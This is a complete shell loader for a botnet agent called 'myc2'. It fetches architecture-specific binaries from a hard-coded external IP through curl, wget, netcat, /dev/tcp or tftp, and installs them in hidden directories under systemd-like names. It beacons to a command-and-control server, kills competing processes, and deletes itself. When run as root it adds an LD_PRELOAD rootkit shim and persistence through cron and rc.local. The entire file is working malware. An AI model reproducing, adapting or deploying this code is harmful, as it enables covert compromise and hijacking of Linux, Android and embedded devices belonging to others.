#!/bin/sh
set -u

trap '' HUP

BASE_URL="${BASE_URL:-http://175.100.42.26:8080}"
AUTH_TOKEN="${AUTH_TOKEN:-}"
TFTP_PORT="${TFTP_PORT:-69}"

VERBOSE="${VERBOSE:-0}"
say() {
  if [ "$VERBOSE" = 1 ]; then echo "[loader] $*"; fi
}

SCRIPT=""
case "$0" in
  */*) SCRIPT="$0" ;;
  *) SCRIPT="./$0" ;;
esac
TMP=""
LOCK_DIR="/tmp/.netd-loader.lock"
LOCK_KEEP=0
KEEP="${KEEP:-0}"
cleanup() {
  if [ -n "$TMP" ] && [ -f "$TMP" ]; then rm -f "$TMP" 2>/dev/null || true; fi
  if [ "$LOCK_KEEP" = 0 ]; then rm -rf "$LOCK_DIR" 2>/dev/null || true; fi
  if [ "$KEEP" = 1 ]; then
    :
  elif [ -n "$SCRIPT" ] && [ -f "$SCRIPT" ]; then
    rm -f "$SCRIPT" 2>/dev/null || true
  fi
}
trap cleanup EXIT
trap 'cleanup; exit 1' INT TERM

MODE="${MODE:-agent}"
case "$MODE" in
  agent|killer) : ;;
  *) echo "[loader] MODE must be 'agent' or 'killer', got '${MODE}'" >&2; exit 1 ;;
esac
BIN_NAME="myc2-${MODE}"
if [ "$MODE" = "killer" ]; then
  DEST_NAME="systemd-netd-ctl"
else
  DEST_NAME="systemd-netd"
fi

IS_ANDROID=0
if command -v getprop >/dev/null 2>&1 || [ -d /system/bin ]; then
  IS_ANDROID=1
fi

UNAME_M=""
if command -v uname >/dev/null 2>&1; then
  UNAME_M="$(uname -m 2>/dev/null || true)"
elif command -v busybox >/dev/null 2>&1; then
  UNAME_M="$(busybox uname -m 2>/dev/null || true)"
fi
ARCH=""
case "$UNAME_M" in
  x86_64|amd64)        ARCH=amd64 ;;
  i386|i486|i586|i686) ARCH=386 ;;
  armv5*|arm5*)        ARCH=armv5 ;;
  armv6*)              ARCH=armv6 ;;
  armv7*|arm8*)        ARCH=armv7 ;;
  aarch64|arm64)       ARCH=arm64 ;;
  mips)                ARCH=mips ;;
  mipsel)              ARCH=mipsle ;;
  mips64)              ARCH=mips64 ;;
  mips64el|mips64le)   ARCH=mips64le ;;
  ppc|powerpc)         ARCH=ppc ;;
  ppc64)               ARCH=ppc64 ;;
  ppc64le)             ARCH=ppc64le ;;
  sh4|sh4a)            ARCH=sh4 ;;
  arc)                 ARCH=arc ;;
  arceb)               ARCH=arceb ;;
  sparc)               ARCH=sparc ;;
  sparc64)             ARCH=sparc ;;
  m68k)                ARCH=m68k ;;
  riscv32|riscv)       ARCH=riscv32 ;;
  riscv64)             ARCH=riscv64 ;;
esac
if [ -z "$ARCH" ] && [ -r /proc/cpuinfo ]; then
  CPU_LINE="$(grep -i -m1 -E 'model name|Processor|CPU architecture|Hardware' /proc/cpuinfo 2>/dev/null || true)"
  case "$CPU_LINE" in
    *AArch64*|*aarch64*|*ARMv8*|*armv8*|*"CPU architecture: 8"*) ARCH=arm64 ;;
    *ARMv7*|*armv7*|*"CPU architecture: 7"*)                     ARCH=armv7 ;;
    *ARMv6*|*armv6*|*"CPU architecture: 6"*)                     ARCH=armv6 ;;
    *ARMv5*|*armv5*|*"CPU architecture: 5"*)                     ARCH=armv5 ;;
    *Intel*|*AMD*)                                                ARCH=amd64 ;;
  esac
fi
if [ -z "$ARCH" ] && [ -r /proc/cpuinfo ]; then
  CPU_ALL="$(head -n 60 /proc/cpuinfo 2>/dev/null || true)"
  case "$CPU_ALL" in
    *AArch64*|*aarch64*|*ARMv8*|*armv8*)   ARCH=arm64 ;;
    *ARMv7*|*armv7*)                       ARCH=armv7 ;;
    *ARMv6*|*armv6*)                       ARCH=armv6 ;;
    *ARMv5*|*armv5*)                       ARCH=armv5 ;;
    *"CPU architecture: 8"*)               ARCH=arm64 ;;
    *"CPU architecture: 7"*)               ARCH=armv7 ;;
    *"CPU architecture: 6"*)               ARCH=armv6 ;;
    *"CPU architecture: 5"*)               ARCH=armv5 ;;
    *Intel*|*AMD*)                         ARCH=amd64 ;;
    *MIPS64*|*mips64*|*Loongson*|*"MIPS 5K"*|*"MIPS 64"*) ARCH=mips64 ;;
    *PowerPC64*|*powerpc64*|*PPC64*|*ppc64*) ARCH=ppc64 ;;
    *POWER8*|*POWER9*|*POWER10*|*pSeries*) ARCH=ppc64 ;;
    *MIPS*|*mips*)                         ARCH=mips ;;
    *PowerPC*|*powerpc*|*PPC*|*altivec*)   ARCH=ppc ;;
    *SuperH*|*supersh*|*SH-4*|*SH4*)       ARCH=sh4 ;;
    *SPARC*|*sparc*)                       ARCH=sparc ;;
    *ColdFire*|*coldfire*|*68[0-9][0-9]0*) ARCH=m68k ;;
    *RV64*|*rv64*)                         ARCH=riscv64 ;;
    *RISC-V*|*riscv*|*risc-v*)             ARCH=riscv32 ;;
  esac
fi
if [ -z "$ARCH" ] && [ -r /proc/cpuinfo ]; then
  ARC_LINE="$(grep -i 'arc' /proc/cpuinfo 2>/dev/null | grep -v -i -E 'architecture|sparc' | head -n 1 || true)"
  if [ -n "$ARC_LINE" ]; then ARCH=arc; fi
fi
case "$ARCH" in
  ppc|ppc64|ppc64le|sh4|arc|arceb|sparc|sparc64|m68k|riscv32) C_ONLY=1 ;;
  *) C_ONLY=0 ;;
esac
if [ -z "$ARCH" ]; then
  echo "[loader] unsupported architecture: '${UNAME_M:-unknown}'" >&2
  exit 1
fi

KVER=""
if command -v uname >/dev/null 2>&1; then
  KVER="$(uname -r 2>/dev/null || true)"
elif command -v busybox >/dev/null 2>&1; then
  KVER="$(busybox uname -r 2>/dev/null || true)"
fi
kernel_is_old() {
  _kv="$1"
  _maj="${_kv%%.*}"; _maj="${_maj%%[!0-9]*}"
  _rest="${_kv#*.}"
  _min="${_rest%%.*}"; _min="${_min%%[!0-9]*}"
  case "$_maj" in ''|*[!0-9]*) return 1 ;; esac
  case "$_min" in ''|*[!0-9]*) return 1 ;; esac
  if [ "$_maj" -lt 2 ]; then return 0; fi
  if [ "$_maj" -gt 2 ]; then return 1; fi
  if [ "$_min" -lt 6 ]; then return 0; fi
  if [ "$_min" -gt 6 ]; then return 1; fi
  _rest2="${_rest#*.}"
  _pat="${_rest2%%.*}"; _pat="${_pat%%[!0-9]*}"
  case "$_pat" in ''|*[!0-9]*) return 1 ;; esac
  [ "$_pat" -lt 16 ]
}
OLD_KERNEL=0
if [ -n "$KVER" ] && kernel_is_old "$KVER"; then
  OLD_KERNEL=1
  C_ONLY=1
  say "kernel $KVER is older than 2.6.16: C agent over tftp+dlr"
fi

if [ "$MODE" = "agent" ] && [ "$OLD_KERNEL" = 0 ] && { [ "$ARCH" = "mips" ] || [ "$ARCH" = "mipsle" ]; }; then
  SOFTFLOAT="${SOFTFLOAT:-auto}"
  if [ "$SOFTFLOAT" = "yes" ]; then
    ARCH="${ARCH}-softfloat"
  elif [ "$SOFTFLOAT" = "no" ]; then
    :
  elif ! grep -qi 'FPU implemented[[:space:]]*:[[:space:]]*yes' /proc/cpuinfo 2>/dev/null; then
    ARCH="${ARCH}-softfloat"
  fi
fi

cpu_cores="unknown"
if [ -r /proc/cpuinfo ]; then
  cpu_cores="$(grep -c '^processor' /proc/cpuinfo 2>/dev/null || true)"
  if [ -z "$cpu_cores" ]; then cpu_cores="unknown"; fi
fi
ram_total="unknown"
if [ -r /proc/meminfo ]; then
  ram_total="$(awk '/MemTotal/ {printf "%.1f GB", $2/1048576}' /proc/meminfo 2>/dev/null || true)"
  if [ -z "$ram_total" ]; then ram_total="unknown"; fi
fi
link_speed="unknown"
iface="$(awk '$2=="00000000" {print $1; exit}' /proc/net/route 2>/dev/null || true)"
if [ -n "$iface" ] && [ -r "/sys/class/net/$iface/speed" ]; then
  link_speed="$(cat "/sys/class/net/$iface/speed" 2>/dev/null || true)"
  if [ -z "$link_speed" ]; then link_speed="unknown"; fi
  link_speed="$link_speed Mbit/s"
fi
say "os=$([ "$IS_ANDROID" = 1 ] && echo android || echo linux) arch=${UNAME_M:-unknown}->$ARCH CPU cores=$cpu_cores RAM=$ram_total iface=${iface:-unknown} link=${link_speed}"

URL="${BASE_URL}/dist/${BIN_NAME}-linux-${ARCH}"

REST="${BASE_URL#*://}"
HOSTPORT="${REST%%/*}"
HPATH="${REST#*/}"
if [ "$HPATH" = "$REST" ]; then HPATH=""; fi
VHOST="${HOSTPORT%%:*}"
VPORT="${HOSTPORT##*:}"
if [ "$VPORT" = "$VHOST" ]; then
  case "$BASE_URL" in
    https://*) VPORT=443 ;;
    *)         VPORT=80 ;;
  esac
fi
VPORT="${PORT:-$VPORT}"
RPATH="/${HPATH:+$HPATH/}dist/${BIN_NAME}-linux-${ARCH}"
PRELOAD_ARCH="${ARCH%-softfloat}"
PRELOAD_RPATH="/${HPATH:+$HPATH/}dist/myc2-preload-linux-${PRELOAD_ARCH}"

http_get() {
  if ! command -v sed >/dev/null 2>&1; then
    return 1
  fi
  if command -v nc >/dev/null 2>&1; then
    rm -f "$2"
    printf 'GET %s HTTP/1.0\r\nHost: %s:%s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' \
      "$1" "$VHOST" "$VPORT" 2>/dev/null \
      | nc -w 10 "$VHOST" "$VPORT" 2>/dev/null \
      | sed '1,/^[[:space:]]*$/d' >"$2" 2>/dev/null
    if [ -s "$2" ]; then
      return 0
    fi
  fi
  if command -v busybox >/dev/null 2>&1; then
    rm -f "$2"
    printf 'GET %s HTTP/1.0\r\nHost: %s:%s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' \
      "$1" "$VHOST" "$VPORT" 2>/dev/null \
      | busybox nc -w 10 "$VHOST" "$VPORT" 2>/dev/null \
      | sed '1,/^[[:space:]]*$/d' >"$2" 2>/dev/null
    if [ -s "$2" ]; then
      return 0
    fi
  fi
  rm -f "$2"
  (
    exec 3<>"/dev/tcp/$VHOST/$VPORT" 2>/dev/null || exit 1
    printf 'GET %s HTTP/1.0\r\nHost: %s:%s\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' \
      "$1" "$VHOST" "$VPORT" >&3 2>/dev/null
    sed '1,/^[[:space:]]*$/d' <&3 >"$2" 2>/dev/null
  ) 2>/dev/null
  if [ -s "$2" ]; then
    return 0
  fi
  rm -f "$2"
  return 1
}

download() {
  rm -f "$1"
  if [ "$OLD_KERNEL" = 1 ]; then
    if dlr_fetch "$1"; then
      return 0
    fi
    rm -f "$1"
    return 1
  fi
  if command -v curl >/dev/null 2>&1 && curl -fsSL -o "$1" "$2" 2>/dev/null && [ -s "$1" ]; then
    return 0
  fi
  rm -f "$1"
  if command -v wget >/dev/null 2>&1 && wget -q -O "$1" "$2" 2>/dev/null && [ -s "$1" ]; then
    return 0
  fi
  rm -f "$1"
  if command -v wget >/dev/null 2>&1 && wget -g -l "$1" -r "$RPATH" -P "$VPORT" "$VHOST" 2>/dev/null && [ -s "$1" ]; then
    return 0
  fi
  rm -f "$1"
  if command -v busybox >/dev/null 2>&1 && busybox wget -q -O "$1" "$2" 2>/dev/null && [ -s "$1" ]; then
    return 0
  fi
  rm -f "$1"
  if http_get "$RPATH" "$1" && [ -s "$1" ]; then
    return 0
  fi
  rm -f "$1"
  return 1
}

tftp_get() {
  command -v tftp >/dev/null 2>&1 || return 1
  rm -f "$2"
  tftp -g -r "$1" -l "$2" "$VHOST" "$TFTP_PORT" 2>/dev/null
  if [ -s "$2" ]; then return 0; fi
  rm -f "$2"
  tftp -g -r "$1" -l "$2" -p "$TFTP_PORT" "$VHOST" 2>/dev/null
  if [ -s "$2" ]; then return 0; fi
  rm -f "$2"
  return 1
}

dlr_fetch() {
  _dlr="/tmp/.netd-dlr.$$"
  rm -f "$_dlr"
  if ! tftp_get "myc2-dlr-linux-${ARCH}" "$_dlr"; then
    rm -f "$_dlr"
    return 1
  fi
  chmod 755 "$_dlr" 2>/dev/null || true
  rm -f "$2"
  "$_dlr" "$VHOST" "$VPORT" "$RPATH" "$2" 2>/dev/null
  _dlr_rc=$?
  rm -f "$_dlr"
  [ "$_dlr_rc" = 0 ] && [ -s "$2" ]
}

DEST_OVERRIDE="${DEST_DIR:-}"
DEST_DIR=""
if [ -n "$DEST_OVERRIDE" ]; then
  DEST_CANDIDATES="$DEST_OVERRIDE"
elif [ "$IS_ANDROID" = 1 ]; then
  DEST_CANDIDATES="/data/local/tmp/.netd /data/.netd /tmp/.netd"
else
  DEST_CANDIDATES="/usr/local/lib/.netd /opt/.netd /data/.netd /var/lib/.netd /mnt/.netd /home/.netd /dev/shm/.netd /run/.netd /var/volatile/.netd /tmp/.netd"
fi

HAVE_DL=0
if command -v curl >/dev/null 2>&1 || command -v wget >/dev/null 2>&1 \
   || command -v busybox >/dev/null 2>&1 || command -v nc >/dev/null 2>&1; then
  HAVE_DL=1
fi
if [ "$HAVE_DL" = 0 ] && [ "$OLD_KERNEL" = 1 ] && command -v tftp >/dev/null 2>&1; then
  HAVE_DL=1
fi
if [ "$HAVE_DL" = 0 ]; then
  if ! ( exec 3<>"/dev/tcp/$VHOST/$VPORT" ) 2>/dev/null; then
    if [ "$OLD_KERNEL" = 1 ]; then
      echo "[loader] no downloader found (an old kernel needs the tftp applet)" >&2
    else
      echo "[loader] no downloader found (need curl, wget, busybox, nc or /dev/tcp)" >&2
    fi
    exit 1
  fi
fi
say "downloading $URL"

boot_id() {
  BOOT=""
  if [ -r /proc/sys/kernel/random/boot_id ]; then
    read -r BOOT </proc/sys/kernel/random/boot_id 2>/dev/null || true
  fi
  printf '%s' "$BOOT"
}
BOOT_NOW="$(boot_id)"

record_is_live() {
  [ -n "$1" ] || return 1
  if [ -n "$3" ] && [ -n "$BOOT_NOW" ] && [ "$3" != "$BOOT_NOW" ]; then
    return 1
  fi
  kill -0 "$1" 2>/dev/null || return 1
  [ -n "$2" ] || return 0
  command -v readlink >/dev/null 2>&1 || return 0
  [ -r "/proc/$1/exe" ] || return 0
  OWNER="$(readlink "/proc/$1/exe" 2>/dev/null || true)"
  [ -z "$OWNER" ] && return 0
  [ "$OWNER" = "$2" ]
}

lock_read() {
  LOCK_PID=""
  LOCK_BIN=""
  LOCK_BOOT=""
  [ -d "$LOCK_DIR" ] || return 1
  read -r LOCK_PID <"$LOCK_DIR/pid" 2>/dev/null || true
  read -r LOCK_BIN <"$LOCK_DIR/bin" 2>/dev/null || true
  read -r LOCK_BOOT <"$LOCK_DIR/boot" 2>/dev/null || true
  return 0
}

lock_acquire() {
  tries=0
  while [ "$tries" -lt 3 ]; do
    tries=$((tries + 1))
    if mkdir "$LOCK_DIR" 2>/dev/null; then
      printf '%s\n' "$$" >"$LOCK_DIR/pid" 2>/dev/null || true
      printf '%s\n' "$BOOT_NOW" >"$LOCK_DIR/boot" 2>/dev/null || true
      return 0
    fi
    lock_read
    if record_is_live "$LOCK_PID" "$LOCK_BIN" "$LOCK_BOOT"; then
      return 1
    fi
    rm -rf "$LOCK_DIR" 2>/dev/null || true
  done
  return 2
}

LOCK_PID=""
LOCK_BIN=""
LOCK_BOOT=""
if [ "$MODE" = "agent" ]; then
  for d in $DEST_CANDIDATES; do
    if [ -s "$d/netd.pid" ]; then
      OLD_PID=""
      OLD_BOOT=""
      { read -r OLD_PID; read -r OLD_BOOT; } <"$d/netd.pid" 2>/dev/null || true
      if record_is_live "$OLD_PID" "$d/$DEST_NAME" "$OLD_BOOT"; then
        say "already running pid=$OLD_PID in $d"
        LOCK_KEEP=1
        exit 0
      fi
    fi
  done

  lock_acquire
  case $? in
    0) : ;;
    1)
      SAME=0
      for d in $DEST_CANDIDATES; do
        if [ "$LOCK_BIN" = "$d/$DEST_NAME" ]; then SAME=1; break; fi
      done
      if [ "$SAME" = 1 ]; then
        say "already running pid=$LOCK_PID at $LOCK_BIN"
        LOCK_KEEP=1
        exit 0
      fi
      say "taking over from pid=$LOCK_PID at $LOCK_BIN"
      kill "$LOCK_PID" 2>/dev/null || true
      n=0
      while [ "$n" -lt 10 ] && kill -0 "$LOCK_PID" 2>/dev/null; do
        sleep 1
        n=$((n + 1))
      done
      kill -9 "$LOCK_PID" 2>/dev/null || true
      rm -rf "$LOCK_DIR" 2>/dev/null || true
      if ! lock_acquire; then
        say "lock still busy; continuing without it"
        LOCK_KEEP=1
      fi
      ;;
    *)
      say "lock unavailable; continuing without it"
      LOCK_KEEP=1
      ;;
  esac
fi

MOUNTINFO="${MOUNTINFO:-/proc/self/mountinfo}"
dir_is_noexec() {
  [ -r "$MOUNTINFO" ] || return 1
  _nx_best=""
  _nx_bestlen=0
  _nx_bestopts=""
  while read -r _nx_id _nx_par _nx_dev _nx_root _nx_mp _nx_opts _nx_rest; do
    case "$_nx_mp" in
      *\\*)
        if command -v sed >/dev/null 2>&1; then
          _nx_mp="$(printf '%s' "$_nx_mp" | sed -e 's/\\040/ /g' -e 's/\\011/\t/g' -e 's/\\012/\n/g' -e 's/\\134/\\/g')"
        fi
        ;;
    esac
    if [ "$_nx_mp" != "/" ]; then
      case "$1" in
        "$_nx_mp"|"$_nx_mp"/*) ;;
        *) continue ;;
      esac
    fi
    _nx_len=${#_nx_mp}
    if [ "$_nx_len" -ge "$_nx_bestlen" ]; then
      _nx_best="$_nx_mp"
      _nx_bestlen="$_nx_len"
      _nx_bestopts="$_nx_opts"
    fi
  done <"$MOUNTINFO"
  [ -n "$_nx_best" ] || return 1
  case ",$_nx_bestopts," in
    *,noexec,*) return 0 ;;
  esac
  return 1
}

dir_is_tmpfs() {
  [ -r "$MOUNTINFO" ] || return 1
  _tf_best=""
  _tf_bestlen=0
  _tf_besttype=""
  while read -r _tf_id _tf_par _tf_dev _tf_root _tf_mp _tf_opts _tf_rest; do
    case "$_tf_mp" in
      *\\*)
        if command -v sed >/dev/null 2>&1; then
          _tf_mp="$(printf '%s' "$_tf_mp" | sed -e 's/\\040/ /g' -e 's/\\011/\t/g' -e 's/\\012/\n/g' -e 's/\\134/\\/g')"
        fi
        ;;
    esac
    if [ "$_tf_mp" != "/" ]; then
      case "$1" in
        "$_tf_mp"|"$_tf_mp"/*) ;;
        *) continue ;;
      esac
    fi
    _tf_len=${#_tf_mp}
    if [ "$_tf_len" -ge "$_tf_bestlen" ]; then
      _tf_best="$_tf_mp"
      _tf_bestlen="$_tf_len"
      _tf_besttype=""
      for _tf_f in $_tf_rest; do
        case "$_tf_f" in
          -) _tf_besttype="next" ;;
          *) if [ "$_tf_besttype" = "next" ]; then _tf_besttype="$_tf_f"; break; fi ;;
        esac
      done
    fi
  done <"$MOUNTINFO"
  [ -n "$_tf_best" ] || return 1
  case "$_tf_besttype" in
    tmpfs|ramfs) return 0 ;;
  esac
  return 1
}

DEST_EXEC=""
DEST_NOEXEC=""
for d in $DEST_CANDIDATES; do
  if dir_is_noexec "$d"; then
    DEST_NOEXEC="$DEST_NOEXEC $d"
  else
    DEST_EXEC="$DEST_EXEC $d"
  fi
done
if [ -n "$DEST_NOEXEC" ]; then
  say "noexec mount(s):$DEST_NOEXEC (tried last)"
fi
DEST_NOEXEC_USED=0
DEST_TMPFS_USED=0

for d in $DEST_EXEC $DEST_NOEXEC; do
  if ! mkdir -p "$d" 2>/dev/null; then
    echo "[loader] cannot create '$d' (read-only FS or no permission); trying next candidate" >&2
    continue
  fi
  if ! ( : >"$d/.netd-w.$$" ) 2>/dev/null; then
    echo "[loader] '$d' is not writable (read-only FS or no space); trying next candidate" >&2
    continue
  fi
  rm -f "$d/.netd-w.$$" 2>/dev/null || true
  TMP="$d/${DEST_NAME}.tmp.$$"
  rm -f "$TMP"
  if ! download "$TMP" "$URL"; then
    echo "[loader] download to '$d' failed (no space or network); trying next candidate" >&2
    rm -f "$TMP"
    continue
  fi
  ELF_BAD=0
  if command -v od >/dev/null 2>&1; then
    ELF_OK="$(od -An -tx1 -N4 "$TMP" 2>/dev/null | tr -d ' \n')"
    if [ -n "$ELF_OK" ] && [ "$ELF_OK" != "7f454c46" ]; then ELF_BAD=1; fi
  else
    ELF_HEAD=""
    if command -v head >/dev/null 2>&1; then
      ELF_HEAD="$(head -c 4 "$TMP" 2>/dev/null || true)"
    fi
    if [ -z "$ELF_HEAD" ] && command -v dd >/dev/null 2>&1; then
      ELF_HEAD="$(dd if="$TMP" bs=4 count=1 2>/dev/null || true)"
    fi
    if [ -n "$ELF_HEAD" ] && [ "$ELF_HEAD" != "$(printf '\177ELF')" ]; then ELF_BAD=1; fi
  fi
  if [ "$ELF_BAD" = 1 ]; then
    echo "[loader] file from '$d' is not an ELF binary (bad URL or HTTP error); trying next candidate" >&2
    rm -f "$TMP"
    continue
  fi
  chmod 755 "$TMP" 2>/dev/null || true
  if [ ! -x "$TMP" ]; then
    echo "[loader] cannot make '$d/${DEST_NAME}.tmp' executable; trying next candidate" >&2
    rm -f "$TMP"
    continue
  fi
  if mv -f "$TMP" "$d/${DEST_NAME}" 2>/dev/null; then
    :
  else
    rm -f "$d/${DEST_NAME}" 2>/dev/null
    if cp "$TMP" "$d/${DEST_NAME}" 2>/dev/null; then
      chmod 755 "$d/${DEST_NAME}" 2>/dev/null || true
      rm -f "$TMP"
    else
      echo "[loader] cannot install '$TMP' -> '$d/${DEST_NAME}' (read-only FS or no space); trying next candidate" >&2
      rm -f "$TMP"
      continue
    fi
  fi
  DEST_DIR="$d"
  case " $DEST_NOEXEC " in
    *" $d "*) DEST_NOEXEC_USED=1 ;;
  esac
  if dir_is_tmpfs "$d"; then DEST_TMPFS_USED=1; fi
  echo "[loader] installed"
  break
done
if [ -z "$DEST_DIR" ]; then
  echo "[loader] cannot install in any candidate directory (read-only FS or no space)" >&2
  if [ "$VERBOSE" = 1 ]; then df -h 2>/dev/null | head -n 5 || true; fi
  exit 1
fi
if [ "$DEST_TMPFS_USED" = 1 ]; then
  say "WARNING: '$DEST_DIR' is tmpfs, agent will not survive a reboot"
fi
if [ "$DEST_NOEXEC_USED" = 1 ]; then
  echo "[loader] WARNING: '$DEST_DIR' is on a noexec mount; the agent is installed but cannot be started" >&2
fi
BIN="${DEST_DIR}/${DEST_NAME}"

CFG=""
LOG="$DEST_DIR/netd.log"
if [ "$MODE" = "killer" ]; then
  LOG="$DEST_DIR/netd-ctl.log"
elif [ "$C_ONLY" = 1 ]; then
  CFG="$DEST_DIR/netd.json"
  cat > "$CFG" <<EOF
{
  "transport": "http",
  "beacon_url": "${BASE_URL}/api/v1/beacon",
  "auth_token": "${AUTH_TOKEN}",
  "install_path": "${BIN}",
  "poll_interval_sec": 30,
  "jitter_sec": 5,
  "stealth": true,
  "auto_start": true,
  "anti_botnet": true,
  "scan_interval_sec": 1800
}
EOF
  say "wrote $CFG"
fi

ARGS=""
if [ "$MODE" = "killer" ]; then
  ARGS=""
elif [ "$C_ONLY" = 1 ]; then
  ARGS="-config $CFG"
elif [ "$IS_ANDROID" = 1 ]; then
  ARGS="-transport http -beacon-url ${BASE_URL}/api/v1/beacon -install-path $BIN -web3-resolver -stealth=false -auto-start=false -anti-botnet=false"
else
  ARGS="-transport http -beacon-url ${BASE_URL}/api/v1/beacon -install-path $BIN -web3-resolver"
fi
if [ -n "$AUTH_TOKEN" ] && [ "$MODE" != "killer" ]; then
  ARGS="$ARGS -auth-token $AUTH_TOKEN"
fi

if [ "$MODE" = "killer" ]; then
  (
    trap '' HUP
    while :; do
      "$BIN" $ARGS >>"$LOG" 2>&1 || true
      sleep 30
    done
  ) &
  say "started $BIN (supervised) pid=$!"
else
  PIDFILE="$DEST_DIR/netd.pid"
  OLD_PID=""
  OLD_BOOT=""
  if [ -s "$PIDFILE" ]; then
    { read -r OLD_PID; read -r OLD_BOOT; } <"$PIDFILE" 2>/dev/null || true
  fi
  if record_is_live "$OLD_PID" "$BIN" "$OLD_BOOT"; then
    say "already running pid=$OLD_PID"
  else
    NEW_PID=""
    for launcher in setsid nohup busybox plain; do
      case "$launcher" in
        setsid)
          command -v setsid >/dev/null 2>&1 || continue
          setsid "$BIN" $ARGS >"$LOG" 2>&1 &
          NEW_PID=$!
          ;;
        nohup)
          command -v nohup >/dev/null 2>&1 || continue
          nohup "$BIN" $ARGS >"$LOG" 2>&1 &
          NEW_PID=$!
          ;;
        busybox)
          command -v busybox >/dev/null 2>&1 || continue
          busybox --list 2>/dev/null | grep -q '^nohup$' || continue
          busybox nohup "$BIN" $ARGS >"$LOG" 2>&1 &
          NEW_PID=$!
          ;;
        plain)
          ( trap '' HUP; exec "$BIN" $ARGS ) >"$LOG" 2>&1 &
          NEW_PID=$!
          ;;
      esac
      sleep 1
      if [ -n "$NEW_PID" ] && kill -0 "$NEW_PID" 2>/dev/null; then
        break
      fi
      NEW_PID=""
    done
    if [ -n "$NEW_PID" ]; then
      printf '%s\n%s\n' "$NEW_PID" "$BOOT_NOW" >"$PIDFILE" 2>/dev/null || true
      if [ -d "$LOCK_DIR" ]; then
        printf '%s\n' "$NEW_PID" >"$LOCK_DIR/pid" 2>/dev/null || true
        printf '%s\n' "$BIN" >"$LOCK_DIR/bin" 2>/dev/null || true
        printf '%s\n' "$BOOT_NOW" >"$LOCK_DIR/boot" 2>/dev/null || true
        LOCK_KEEP=1
      fi
      say "started $BIN pid=$NEW_PID"
    else
      echo "[loader] could not start $BIN (see $LOG)" >&2
    fi
  fi
  if [ "$IS_ANDROID" = 0 ] && [ "$DEST_TMPFS_USED" = 0 ] && [ "$(id -u 2>/dev/null || echo 1)" = 0 ]; then
    PRELOAD_LIB="/usr/local/lib/libsystemd-netd.so"
    PRELOAD_TMP="/usr/local/lib/.libsystemd-netd.so.$$"
    if mkdir -p /usr/local/lib 2>/dev/null; then
      rm -f "$PRELOAD_TMP" 2>/dev/null || true
      if download "$PRELOAD_TMP" "${BASE_URL}${PRELOAD_RPATH}" && [ -s "$PRELOAD_TMP" ]; then
        chmod 644 "$PRELOAD_TMP" 2>/dev/null || true
        PRELOAD_OK=0
        PRELOAD_MARK="/tmp/.netd-preload.$$"
        rm -f "$PRELOAD_MARK" 2>/dev/null || true
        for probe in /bin/sh /usr/bin/sh /bin/true /usr/bin/true /bin/ls; do
          [ -x "$probe" ] || continue
          rm -f "$PRELOAD_MARK" 2>/dev/null || true
          case "$probe" in
            *sh) LD_PRELOAD="$PRELOAD_TMP" MYC2_PRELOAD_MARKER="$PRELOAD_MARK" "$probe" -c : >/dev/null 2>&1 ;;
            *)   LD_PRELOAD="$PRELOAD_TMP" MYC2_PRELOAD_MARKER="$PRELOAD_MARK" "$probe" >/dev/null 2>&1 ;;
          esac
          if [ -f "$PRELOAD_MARK" ]; then PRELOAD_OK=1; break; fi
        done
        rm -f "$PRELOAD_MARK" 2>/dev/null || true
        if [ "$PRELOAD_OK" = 1 ]; then
          if mv -f "$PRELOAD_TMP" "$PRELOAD_LIB" 2>/dev/null; then
            if [ -f /etc/ld.so.preload ]; then
              grep -v -F -x "$PRELOAD_LIB" /etc/ld.so.preload >/etc/ld.so.preload.netd 2>/dev/null || true
              cat /etc/ld.so.preload.netd >/etc/ld.so.preload 2>/dev/null || true
              rm -f /etc/ld.so.preload.netd 2>/dev/null || true
            fi
            printf '%s\n' "$PRELOAD_LIB" >>/etc/ld.so.preload 2>/dev/null || true
            say "preload armed via $PRELOAD_LIB"
          else
            rm -f "$PRELOAD_TMP" 2>/dev/null || true
          fi
        else
          say "preload shim did not load; left out"
          rm -f "$PRELOAD_TMP" 2>/dev/null || true
        fi
      else
        rm -f "$PRELOAD_TMP" 2>/dev/null || true
      fi
    fi
  fi
  if [ "$IS_ANDROID" = 0 ] && [ "$DEST_TMPFS_USED" = 0 ]; then
    LOADER_COPY="$DEST_DIR/netd.sh"
    if [ -f "$SCRIPT" ] && [ "$SCRIPT" != "$LOADER_COPY" ]; then
      cp "$SCRIPT" "$LOADER_COPY" 2>/dev/null || true
      chmod 755 "$LOADER_COPY" 2>/dev/null || true
    fi
    if [ -x "$LOADER_COPY" ]; then
      LINE="KEEP=1 DEST_DIR=$DEST_DIR $LOADER_COPY >/dev/null 2>&1"
    else
      LINE="$BIN $ARGS >/dev/null 2>&1"
    fi
    if [ -d /etc/cron.d ] && [ -w /etc/cron.d ]; then
      printf '@reboot root %s\n' "$LINE" >/etc/cron.d/netd 2>/dev/null || true
    fi
    if [ -f /etc/rc.local ] && [ -w /etc/rc.local ]; then
      if ! grep -q "$DEST_NAME" /etc/rc.local 2>/dev/null; then
        if sed "\$i $LINE" /etc/rc.local >/etc/rc.local.netd 2>/dev/null; then
          cat /etc/rc.local.netd >/etc/rc.local 2>/dev/null || true
          rm -f /etc/rc.local.netd 2>/dev/null || true
        fi
      fi
    fi
  fi
fi
sleep 2

echo "[loader] done"
